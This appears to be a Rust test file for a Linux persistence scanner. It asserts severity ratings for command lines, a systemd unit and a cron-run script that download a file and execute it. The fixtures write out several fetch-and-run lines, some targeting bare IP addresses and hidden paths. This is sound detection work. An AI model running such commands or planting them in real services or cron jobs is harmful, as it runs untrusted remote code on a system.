//! A file that is downloaded and then run, in one command line, in the lines of a unit and in a
//! script: High, Critical when it comes from a bare address. Checked, unpacked or only saved
//! downloads stay as they were. Made-up lines and files.

use scanner::modules::common::analyze_command;
use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

fn write(root: &Path, abs: &str, content: &str, mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

fn scan(root: &Path) -> Report {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n", 0o644);
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n", 0o644);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_download_that_the_line_runs_is_high() {
    for line in [
        "curl -so /opt/.x https://example.org/x; sh /opt/.x",
        "wget -O /opt/a https://example.org/a && chmod +x /opt/a && /opt/a",
        "wget -q https://example.org/tool.sh && bash tool.sh",
        "curl -fsSLO https://example.org/get.sh; sh ./get.sh",
        "curl -s https://example.org/a > /var/cache/dl/a; chmod 755 /var/cache/dl/a; /var/cache/dl/a",
        "curl -so /var/cache/dl/a https://example.org/a; mv /var/cache/dl/a /usr/local/bin/b; /usr/local/bin/b",
        "curl -so /var/cache/dl/a https://example.org/a && cp /var/cache/dl/a /opt/ && /opt/a",
        "curl --output=/var/cache/dl/p.py https://example.org/p.py; python3 /var/cache/dl/p.py",
    ] {
        assert_eq!(worst(line), Some(Severity::High), "{line}");
    }
}

#[test]
fn a_download_from_a_bare_address_that_is_run_is_critical() {
    for line in [
        "curl -so /opt/.x http://203.0.113.9/x; sh /opt/.x",
        "wget -O /var/cache/dl/k http://[2001:db8::9]:8080/k && /var/cache/dl/k",
    ] {
        assert_eq!(worst(line), Some(Severity::Critical), "{line}");
    }
}

#[test]
fn checked_unpacked_and_only_saved_downloads_stay_medium() {
    for line in [
        "curl -so /var/cache/dl/a.tgz https://example.org/a.tgz && tar xzf /var/cache/dl/a.tgz -C /opt && /opt/a/install",
        "curl -so x.sh https://example.org/x.sh && sha256sum -c x.sh.sha256 && sh x.sh",
        "curl -so x.sh https://example.org/x.sh && echo 'abc  x.sh' | sha256sum --check && sh x.sh",
        "wget -O /var/cache/dl/k.deb https://example.org/k.deb && dpkg -i /var/cache/dl/k.deb",
        "curl -so /var/cache/list.txt https://example.org/list.txt",
        "sh /opt/run.sh; curl -so /opt/run.sh https://example.org/run.sh",
    ] {
        assert_eq!(worst(line), Some(Severity::Medium), "{line}: {:?}", analyze_command(line, &Config::default()));
    }
}

#[test]
fn a_unit_whose_lines_download_and_run_a_file_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/systemd/system/fetch.service",
        "[Service]\nExecStartPre=/usr/bin/wget -O /opt/a https://example.org/a\nExecStartPre=/bin/chmod +x /opt/a\nExecStart=/opt/a\n",
        0o644,
    );
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-SYSTEMD-EXEC").map(|f| f.severity).collect();
    assert_eq!(
        found,
        [Severity::High],
        "{:?}",
        report.findings.iter().map(|f| (&f.rule, f.severity)).collect::<Vec<_>>()
    );
}

#[test]
fn a_script_that_downloads_a_file_on_one_line_and_runs_it_on_another_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/cron.d/update", "*/30 * * * * root /usr/local/sbin/update.sh\n", 0o644);
    write(
        root,
        "/usr/local/sbin/update.sh",
        "#!/bin/sh\ncurl -so /var/cache/dl/.u https://example.org/u\nchmod +x /var/cache/dl/.u\n/var/cache/dl/.u\n",
        0o755,
    );
    let report = scan(root);
    let worst = report
        .findings
        .iter()
        .filter(|f| {
            f.evidence.contains("/usr/local/sbin/update.sh") || f.subjects.iter().any(|s| s.contains("update.sh"))
        })
        .map(|f| f.severity)
        .max();
    assert!(
        worst.is_some_and(|s| s >= Severity::High),
        "{:?}",
        report.findings.iter().map(|f| (&f.rule, f.severity, &f.evidence)).collect::<Vec<_>>()
    );
}
